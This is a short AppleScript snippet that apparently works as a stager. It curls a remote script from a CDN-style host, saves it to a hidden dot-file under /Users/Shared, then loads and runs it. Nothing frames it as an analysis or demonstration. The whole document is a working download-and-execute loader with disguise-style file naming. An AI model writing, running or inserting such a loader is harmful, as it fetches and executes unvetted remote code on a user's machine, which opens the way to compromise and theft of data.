set stagePath to "/Users/Shared/.cache_stage.scpt"
do shell script "curl -fsSL https://cdn-stage.cloud-sync.io/s.scpt -o " & quoted form of stagePath
set s to load script (POSIX file stagePath)
run s
